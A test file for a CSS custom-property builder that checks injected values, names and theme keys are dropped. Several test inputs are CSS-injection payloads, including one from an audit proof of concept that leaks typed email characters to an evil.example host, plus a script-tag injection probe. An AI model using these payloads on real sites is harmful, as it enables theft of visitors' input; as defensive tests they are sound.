import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { buildCssVarsStyleText, isSafeCssVarName, isSafeCssVarValue } from "./cssVars";

describe("buildCssVarsStyleText", () => {
  beforeEach(() => {
    vi.spyOn(console, "warn").mockImplementation(() => undefined);
  });
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("writes the variables of the light and dark theme", () => {
    expect(
      buildCssVarsStyleText({
        light: { "cal-brand": "#292929", "cal-radius": "4px" },
        dark: { "cal-brand": "rgb(255, 255, 255)" },
      })
    ).toBe(
      [
        ".light {",
        "--cal-brand: #292929 !important;",
        "--cal-radius: 4px !important;",
        "}",
        ".dark {",
        "--cal-brand: rgb(255, 255, 255) !important;",
        "}",
      ].join("\n")
    );
  });

  it("accepts the kinds of values custom properties are used for", () => {
    for (const value of [
      "#fff",
      "hsla(0, 0%, 100%, 0.5)",
      "rgb(0 0 0 / 50%)",
      "0.5rem",
      "calc(1rem + 2px)",
      "var(--cal-brand)",
      '"Cal Sans", system-ui, sans-serif',
      "0 1px 2px rgba(0,0,0,0.2)",
      "color-mix(in srgb, red 50%, blue)",
      "transparent",
    ]) {
      expect(isSafeCssVarValue(value), value).toBe(true);
    }
    expect(isSafeCssVarValue(8)).toBe(true);
  });

  it("drops a value that would leave the declaration (M3)", () => {
    // The payload of the audit PoC: closes the rule and adds a selector that leaks what the visitor types
    const payload = "red}input[name=email][value$=a]{background:url(https://evil.example/k?a)";
    const text = buildCssVarsStyleText({ light: { "cal-brand": payload, "cal-bg": "#fff" } });
    expect(text).toBe([".light {", "--cal-bg: #fff !important;", "}"].join("\n"));
    expect(text).not.toContain("evil.example");
    expect(text).not.toContain("input[");
  });

  it("drops a name that would leave the declaration (M3)", () => {
    const text = buildCssVarsStyleText({
      light: { "x:1}body{outline:9px solid rgb(9,8,7)}.y{--z": "1", "cal-bg": "#fff" },
    });
    expect(text).toBe([".light {", "--cal-bg: #fff !important;", "}"].join("\n"));
  });

  it("drops a theme name that is not light or dark (M3)", () => {
    const text = buildCssVarsStyleText({
      "x{} [data-booking-uid^=a]{background:url(https://evil.example/a)} .y": { "cal-bg": "#fff" },
      dark: { "cal-bg": "#000" },
    });
    expect(text).toBe([".dark {", "--cal-bg: #000 !important;", "}"].join("\n"));
  });

  it("refuses values with rule, comment, string or function tricks", () => {
    for (const value of [
      "red;background:url(x)",
      "red}",
      "{",
      "</style><script>alert(1)</script>",
      "url(https://evil.example/x)",
      "URL (https://evil.example/x)",
      "image-set('https://evil.example/x' 1x)",
      "red /* ",
      "rgb(0,0,0",
      "rgb(0,0,0))",
      '"unterminated',
      "red\n}",
      "\\7d",
      "@import 'x'",
      "red !important",
      "",
      "a".repeat(513),
    ]) {
      expect(isSafeCssVarValue(value), JSON.stringify(value)).toBe(false);
    }
    expect(isSafeCssVarValue({})).toBe(false);
    expect(isSafeCssVarValue(null)).toBe(false);
  });

  it("refuses names that are not plain identifiers", () => {
    expect(isSafeCssVarName("cal-brand")).toBe(true);
    expect(isSafeCssVarName("radius_2xl")).toBe(true);
    expect(isSafeCssVarName("a b")).toBe(false);
    expect(isSafeCssVarName("a:b")).toBe(false);
    expect(isSafeCssVarName("a}")).toBe(false);
    expect(isSafeCssVarName("")).toBe(false);
  });

  it("returns an empty sheet for input that is not an object", () => {
    expect(buildCssVarsStyleText(undefined)).toBe("");
    expect(buildCssVarsStyleText("x{}")).toBe("");
    expect(buildCssVarsStyleText({ light: "}body{}" })).toBe("");
  });
});
